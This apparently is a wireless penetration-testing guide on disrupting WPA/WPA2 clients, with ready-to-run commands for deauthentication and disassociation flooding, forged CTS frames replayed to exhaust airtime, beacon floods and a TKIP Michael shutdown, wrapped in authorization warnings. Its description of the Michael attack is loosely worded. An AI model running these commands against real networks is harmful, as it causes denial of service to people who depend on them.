---
description: WPA/WPA2 client disruption and resilience tests.
icon: link-slash
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - wifi
  - wpa
  - wpa2
  - client-disruption
  - wireless-testing
---

# Client Disruption Tests

These pages group active wireless tests that can affect association, airtime, or client connectivity.

## Contents

| Topic | Scope |
| --- | --- |
| [Targeted Deauthentication Attack](#targeted-deauthentication-attack) | Validate client resilience with scoped deauthentication testing. |
| [Global Deauthentication Attack - Broadcast MAC Address](#global-deauthentication-attack-broadcast-mac-address) | Document broadcast deauthentication behavior and impact. |
| [CTS Frame Attack - Network Bandwidth Hijacking](#cts-frame-attack-network-bandwidth-hijacking) | Analyze CTS control frames and medium reservation abuse. |
| [Beacon Flood Mode Attack](#beacon-flood-mode-attack) | Assess fabricated beacon broadcasts in a test network. |
| [Disassociation Amok Mode Attack](#disassociation-amok-mode-attack) | Test disassociation behavior against approved client devices. |
| [Michael Shutdown Exploitation - Remote Router Shutdown](#michael-shutdown-exploitation-remote-router-shutdown) | Assess legacy TKIP countermeasure behavior and router stability. |

## Targeted Deauthentication Attack <a href="#targeted-deauthentication-attack" id="targeted-deauthentication-attack"></a>

This test verifies how a lab client responds to controlled deauthentication. It requires explicit authorization for the access point and client.

{% hint style="danger" %}
Deauthentication interrupts connectivity. Never send it to networks or devices outside your authorization.
{% endhint %}

### Prepare the capture <a href="#targeted-deauthentication-attack-prepare-the-capture" id="targeted-deauthentication-attack-prepare-the-capture"></a>

Capture traffic for the authorized ESSID on its channel:

```bash
airodump-ng --channel 11 -w CAPTURE --essid WIFI wlan0mon
```

<figure><img src="../../../.gitbook/assets/{920509CB-C5F7-400E-B9C8-EDBF3048B826}.png" alt=""><figcaption></figcaption></figure>

### Identify the lab client <a href="#targeted-deauthentication-attack-identify-the-lab-client" id="targeted-deauthentication-attack-identify-the-lab-client"></a>

Review the client table and confirm that the station is in scope. The frame counter helps identify recent activity.

```bash
46:E9:89:14:07:36
```

### Run a limited test <a href="#targeted-deauthentication-attack-run-a-limited-test" id="targeted-deauthentication-attack-run-a-limited-test"></a>

Send a limited number of frames to the authorized client. Replace the example values with lab values.

```bash
aireplay-ng --deauth 10 -e ATIC2 -c 46:E9:89:14:07:36 wlan0mon
```

The test temporarily disconnects the client. The reconnection can generate a handshake for capture validation.

<figure><img src="../../../.gitbook/assets/{6F544BDD-3DAC-4382-8DB3-8DA6D6EA1D11}.png" alt=""><figcaption></figcaption></figure>

---

## Global Deauthentication Attack - Broadcast MAC Address <a href="#global-deauthentication-attack-broadcast-mac-address" id="global-deauthentication-attack-broadcast-mac-address"></a>

Broadcast deauthentication frames can affect every client on an access point. This behavior has a high operational impact.

### Impact <a href="#global-deauthentication-attack-broadcast-mac-address-impact" id="global-deauthentication-attack-broadcast-mac-address-impact"></a>

A broadcast test can disconnect several devices at once. It can also affect services that depend on the wireless network.

### Responsible use <a href="#global-deauthentication-attack-broadcast-mac-address-responsible-use" id="global-deauthentication-attack-broadcast-mac-address-responsible-use"></a>

Before running these tests, define the target devices, maintenance window, and recovery mechanism.

### Lab commands <a href="#global-deauthentication-attack-broadcast-mac-address-lab-commands" id="global-deauthentication-attack-broadcast-mac-address-lab-commands"></a>

Send a limited broadcast deauthentication test:

```bash
aireplay-ng --deauth 10 -e WIFI -c FF:FF:FF:FF:FF:FF wlan0mon
```

You can also omit the client parameter to use broadcast mode:

```bash
aireplay-ng --deauth 10 -e WIFI wlan0mon
```

Use `0` when the scoped test requires continuous frames:

```bash
aireplay-ng --deauth 0 -e WIFI -c FF:FF:FF:FF:FF:FF wlan0mon
```

{% hint style="danger" %}
Do not use broadcast deauthentication on production networks. It can cause widespread denial of service.
{% endhint %}

### Recommended evidence <a href="#global-deauthentication-attack-broadcast-mac-address-recommended-evidence" id="global-deauthentication-attack-broadcast-mac-address-recommended-evidence"></a>

Document the scope, duration, and test clients. Also record connectivity recovery and any observed protections.

<figure><img src="../../../.gitbook/assets/{BBAB37B8-6C26-4CEF-8285-8E9687546B57}.png" alt=""><figcaption></figcaption></figure>

---

## CTS Frame Attack - Network Bandwidth Hijacking <a href="#cts-frame-attack-network-bandwidth-hijacking" id="cts-frame-attack-network-bandwidth-hijacking"></a>

The IEEE 802.11 standard defines RTS (_Request to Send_) and CTS (_Clear to Send_) control frames to reduce long collisions caused by hidden nodes.

### RTS and CTS control frames <a href="#cts-frame-attack-network-bandwidth-hijacking-rts-and-cts-control-frames" id="cts-frame-attack-network-bandwidth-hijacking-rts-and-cts-control-frames"></a>

<figure><img src="../../../.gitbook/assets/{82B0E335-2263-4B11-9B72-618A4886B3DA}.png" alt="" width="375"><figcaption></figcaption></figure>

A CTS frame includes a duration value. This value is expressed in microseconds and ranges from `0` to `32767`.

### Inspect a CTS frame <a href="#cts-frame-attack-network-bandwidth-hijacking-inspect-a-cts-frame" id="cts-frame-attack-network-bandwidth-hijacking-inspect-a-cts-frame"></a>

<figure><img src="../../../.gitbook/assets/{EAF8A9A0-09BB-416E-87C8-EDA22CBE5B5B}.png" alt=""><figcaption></figcaption></figure>

An abnormally high duration value can reserve the wireless medium for longer than expected. The receiver address identifies the access point, and the FCS provides frame integrity checking.

{% hint style="warning" %}
Before testing control frames, confirm authorization, target devices, and recovery steps. Manipulated CTS frames can disrupt wireless connectivity.
{% endhint %}

### Capture the authorized network <a href="#cts-frame-attack-network-bandwidth-hijacking-capture-the-authorized-network" id="cts-frame-attack-network-bandwidth-hijacking-capture-the-authorized-network"></a>

Start Airodump-ng on the target channel:

{% code overflow="wrap" %}
```bash
airodump-ng --channel 11 -w CAPTURE --essid ATIC2 wlan0mon
```
{% endcode %}

### Identify CTS frames <a href="#cts-frame-attack-network-bandwidth-hijacking-identify-cts-frames" id="cts-frame-attack-network-bandwidth-hijacking-identify-cts-frames"></a>

Use TShark to display CTS frames from the capture:

{% code overflow="wrap" %}
```bash
tshark -r CAPTURE-01.cap -Y "wlan.fc.type_subtype==28" 2>/dev/null
```
{% endcode %}

The output confirms whether the capture contains CTS (_Clear to Send_) frames.

<figure><img src="../../../.gitbook/assets/{DF019832-768B-43D6-87BE-7A843690595F}.png" alt=""><figcaption></figcaption></figure>

### Review duration values <a href="#cts-frame-attack-network-bandwidth-hijacking-review-duration-values" id="cts-frame-attack-network-bandwidth-hijacking-review-duration-values"></a>

List unique CTS duration values:

{% code overflow="wrap" %}
```bash
tshark -r CAPTURE-01.cap -Y "wlan.fc.type_subtype==28" -Tfields -e wlan.duration 2>/dev/null | sort -u
```
{% endcode %}

Alternatively, inspect the duration field in JSON output:

{% code overflow="wrap" %}
```bash
tshark -r CAPTURE-01.cap -Y "wlan.fc.type_subtype==28" -Tjson 2>/dev/null | grep 'wlan.duration'
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{A9746E6B-E7EA-4A42-A192-9F2B7E14BE2C}.png" alt=""><figcaption></figcaption></figure>

### Validate the impact <a href="#cts-frame-attack-network-bandwidth-hijacking-validate-the-impact" id="cts-frame-attack-network-bandwidth-hijacking-validate-the-impact"></a>

Use a dedicated access point and test client. Record a baseline before introducing any test frames.

1. Measure normal throughput, latency, and packet loss.
2. Use the access point BSSID as the receiver address.
3. Compare the measurements after the scoped test.

A duration of `30000` represents 30 milliseconds. The duration field uses microseconds, not milliseconds.

### Interpret the results <a href="#cts-frame-attack-network-bandwidth-hijacking-interpret-the-results" id="cts-frame-attack-network-bandwidth-hijacking-interpret-the-results"></a>

Repeated CTS frames with high duration values can cause nearby stations to defer transmission. This reduces available airtime and can lower network throughput.

Compare the captured duration values with the baseline. Record whether clients remain connected and whether performance recovers after the test stops.

### Document defensive findings <a href="#cts-frame-attack-network-bandwidth-hijacking-document-defensive-findings" id="cts-frame-attack-network-bandwidth-hijacking-document-defensive-findings"></a>

Report the affected channel, access point, test duration, and observed client impact. Include the baseline and recovery measurements.

Monitor for repeated CTS frames with unusual duration values. Keep access point firmware current and investigate unexpected airtime saturation.

### Inspect CTS frames with Wireshark <a href="#cts-frame-attack-network-bandwidth-hijacking-inspect-cts-frames-with-wireshark" id="cts-frame-attack-network-bandwidth-hijacking-inspect-cts-frames-with-wireshark"></a>

Open the capture directly in Wireshark:

{% code overflow="wrap" %}
```bash
wireshark CAPTURE-01.cap > /dev/null 2>&1 & disown
```
{% endcode %}

Apply the following display filter:

{% code overflow="wrap" %}
```bash
wlan.fc.type_subtype==28
```
{% endcode %}

The IEEE 802.11 details also show the duration value (110 microseconds)

<figure><img src="../../../.gitbook/assets/{23210DB6-6743-41F1-8332-DF822D6D9D56}.png" alt=""><figcaption></figcaption></figure>

### Export a selected CTS frame <a href="#cts-frame-attack-network-bandwidth-hijacking-export-a-selected-cts-frame" id="cts-frame-attack-network-bandwidth-hijacking-export-a-selected-cts-frame"></a>

Select a CTS frame and use **File → Export Specified Packets**. Choose **Selected packet only** to export only that frame.

<figure><img src="../../../.gitbook/assets/{2BE715F8-7661-466E-B708-4A066CF1F918}.png" alt=""><figcaption></figcaption></figure>

### Inspect the exported frame with GHex <a href="#cts-frame-attack-network-bandwidth-hijacking-inspect-the-exported-frame-with-ghex" id="cts-frame-attack-network-bandwidth-hijacking-inspect-the-exported-frame-with-ghex"></a>

Open the exported capture with GHex:

{% code overflow="wrap" %}
```bash
ghex ctsframe.pcap > /dev/null 2>&1 &
```
{% endcode %}

The exported file may not contain the expected frame. In that case, capture directly from the monitor-mode interface and verify the frame in Wireshark.

<figure><img src="../../../.gitbook/assets/{0534BE4D-5D1E-469F-970B-C27922720AEB}.png" alt=""><figcaption></figcaption></figure>

### Capture directly with Wireshark <a href="#cts-frame-attack-network-bandwidth-hijacking-capture-directly-with-wireshark" id="cts-frame-attack-network-bandwidth-hijacking-capture-directly-with-wireshark"></a>

Capture directly when the exported file does not contain the expected CTS frame.

Open Wireshark, select the `wlan0mon` interface, and apply the CTS display filter:

{% code overflow="wrap" %}
```bash
wlan.fc.type_subtype==28
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{69AE25D8-57F9-45B4-BDB6-526FF1ABED20}.png" alt=""><figcaption></figcaption></figure>

For example, the first frame shows a duration of 132 microseconds. Confirm that its destination address matches the authorized test access point.

<figure><img src="../../../.gitbook/assets/{0E68F015-660F-4787-9FDD-253A19173820}.png" alt=""><figcaption></figcaption></figure>

Export the selected frame as `ctsframe.pcap`.

Open the file and locate the duration value. The bytes after the 12-character MAC address are `84 00`.

{% code overflow="wrap" %}
```bash
ghex ctsframe.pcap > /dev/null 2>&1 &
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{1C5725CF-AAD4-4583-8351-9F97B600C784}.png" alt=""><figcaption></figcaption></figure>

Converting `0x0084` to decimal produces the same value shown in the packet: 132.

{% code overflow="wrap" %}
```
python

0x0084
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{92A2A5B4-9573-4147-89C7-36FB890F5E2F}.png" alt=""><figcaption></figcaption></figure>

Convert 30000 to hexadecimal:

{% code overflow="wrap" %}
```python
python

hex(30000)
```
{% endcode %}

The result is:

* 0x7530

<figure><img src="../../../.gitbook/assets/{4B610428-0F06-4222-862A-2510B08995F4}.png" alt=""><figcaption></figcaption></figure>

For this scoped test, replace `84 00` with `30 75`. The bytes use little-endian order.

<figure><img src="../../../.gitbook/assets/{6B478B0A-AAD7-4C45-800C-9BEFB89265AD}.png" alt=""><figcaption></figcaption></figure>

Open the capture again to verify the change:

{% code overflow="wrap" %}
```bash
wireshark ctsframe.pcap  > /dev/null 2>&1 & disown
```
{% endcode %}

Wireshark now shows a duration of 30,000 microseconds.

<figure><img src="../../../.gitbook/assets/{CF7AAF3A-4C86-46A0-B655-83081F129D76}.png" alt=""><figcaption></figcaption></figure>

Before using the following command, confirm the target device, channel, duration, and recovery window. It repeatedly transmits the test frame to measure network impact.

{% code overflow="wrap" %}
```bash
tcpreplay --intf1=wlan0mon --topspeed --loop=2000 ctsframe.pcap 2>/dev/null
```
{% endcode %}

The command loops through 2,000 packets. Each packet advertises a 30,000-microsecond duration, which can exhaust available airtime.

<figure><img src="../../../.gitbook/assets/{16E5A880-97BA-4D46-B71C-A6BCF5159476}.png" alt=""><figcaption></figcaption></figure>

---

## Beacon Flood Mode Attack <a href="#beacon-flood-mode-attack" id="beacon-flood-mode-attack"></a>

Access points broadcast beacon frames to advertise wireless networks. Clients use these frames to discover available networks and connect.

A beacon flood broadcasts many fabricated beacon frames on a channel. These frames can advertise multiple network names and consume airtime.

{% hint style="warning" %}
Before running beacon-flood tests, confirm the target channel, affected devices, authorization, and recovery window. The technique can disrupt nearby wireless networks.
{% endhint %}

### Create a network-name list <a href="#beacon-flood-mode-attack-create-a-network-name-list" id="beacon-flood-mode-attack-create-a-network-name-list"></a>

Create a text file containing test network names:

{% code overflow="wrap" %}
```bash
for i in $(seq 1 10); do echo "whoami$i" >> whoami.txt ;done
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{D0129F22-A742-423B-A387-175DB8E3B4D1}.png" alt=""><figcaption></figcaption></figure>

### Broadcast test beacons on a channel <a href="#beacon-flood-mode-attack-broadcast-test-beacons-on-a-channel" id="beacon-flood-mode-attack-broadcast-test-beacons-on-a-channel"></a>

Use `mdk3` to advertise the test network names on channel 4:

{% code overflow="wrap" %}
```bash
mdk3 wlan0mon b -f whoami.txt -a -s 1000 -c 4
```
{% endcode %}

The advertised test networks appear in the client’s available-network list.

<figure><img src="../../../.gitbook/assets/WhatsApp Image 2026-08-06 at 9.37.40 PM.jpeg" alt="" width="370"><figcaption></figcaption></figure>

### Broadcast without a name list <a href="#beacon-flood-mode-attack-broadcast-without-a-name-list" id="beacon-flood-mode-attack-broadcast-without-a-name-list"></a>

You can also run the test without specifying a network-name file:

{% code overflow="wrap" %}
```bash
mdk3 wlan0mon b -c 4
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{9F8C417E-AB1B-4DDE-84A7-8B1E9DE4459A}.png" alt=""><figcaption></figcaption></figure>

---

## Disassociation Amok Mode Attack <a href="#disassociation-amok-mode-attack" id="disassociation-amok-mode-attack"></a>

This is a targeted disassociation test. Use allowlists or blocklists to define the client stations included in the authorized test.

{% hint style="warning" %}
Run this test against equipment you own or are authorized to assess. Disassociation frames interrupt wireless client connectivity.
{% endhint %}

### Capture the target network <a href="#disassociation-amok-mode-attack-capture-the-target-network" id="disassociation-amok-mode-attack-capture-the-target-network"></a>

Start Airodump-ng on the target channel and access point:

{% code overflow="wrap" %}
```bash
airodump-ng --channel 4 -w CAPTURE --bssid 70:4F:57:CA:D9:73 wlan0mon
```
{% endcode %}

### Create the client blocklist <a href="#disassociation-amok-mode-attack-create-the-client-blocklist" id="disassociation-amok-mode-attack-create-the-client-blocklist"></a>

In a separate terminal, create a `blacklist` file. Add the station MAC addresses to include:

{% code overflow="wrap" %}
```bash
46:E9:89:14:07:36
48:A4:72:04:F3:4E
```
{% endcode %}

### Run the scoped test <a href="#disassociation-amok-mode-attack-run-the-scoped-test" id="disassociation-amok-mode-attack-run-the-scoped-test"></a>

Use `mdk3` with the blocklist on channel 4:

{% code overflow="wrap" %}
```bash
mdk3 wlan0mon d -w blacklist -c 4
```
{% endcode %}

The tool sends disassociation frames repeatedly. The listed devices may disconnect about every three seconds.

<figure><img src="../../../.gitbook/assets/{6307894A-F562-4162-B494-2B6745347056}.png" alt=""><figcaption></figcaption></figure>

---

## Michael Shutdown Exploitation - Remote Router Shutdown <a href="#michael-shutdown-exploitation-remote-router-shutdown" id="michael-shutdown-exploitation-remote-router-shutdown"></a>

This test can cause a router to restart or stop responding. When clients reconnect to the access point, an assessment can observe the reconnection process.

### Technical behavior <a href="#michael-shutdown-exploitation-remote-router-shutdown-technical-behavior" id="michael-shutdown-exploitation-remote-router-shutdown-technical-behavior"></a>

1. A crafted network request or packet reaches the router.
2. A firmware flaw prevents the router from processing it correctly.
3. The router may freeze, restart, or stop responding.
4. Connected devices temporarily lose network access.

This does not necessarily power off the router or provide full control. It often causes only a temporary service interruption.

The exact behavior depends on the router model, firmware, and vulnerable service. Some scenarios also require access to the same Wi-Fi network.

{% hint style="warning" %}
Before running this test, confirm the target access point, affected clients, authorization, and recovery plan. It can interrupt connectivity for every client on the target access point.
{% endhint %}

### Run the scoped test <a href="#michael-shutdown-exploitation-remote-router-shutdown-run-the-scoped-test" id="michael-shutdown-exploitation-remote-router-shutdown-run-the-scoped-test"></a>

Copy the access point BSSID and use it as the target:

{% code overflow="wrap" %}
```bash
mdk3 wlan0mon m -t 70:4F:57:CA:D9:73
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{54E0E7B0-9070-469C-9B0D-1D900A1C1103}.png" alt=""><figcaption></figcaption></figure>
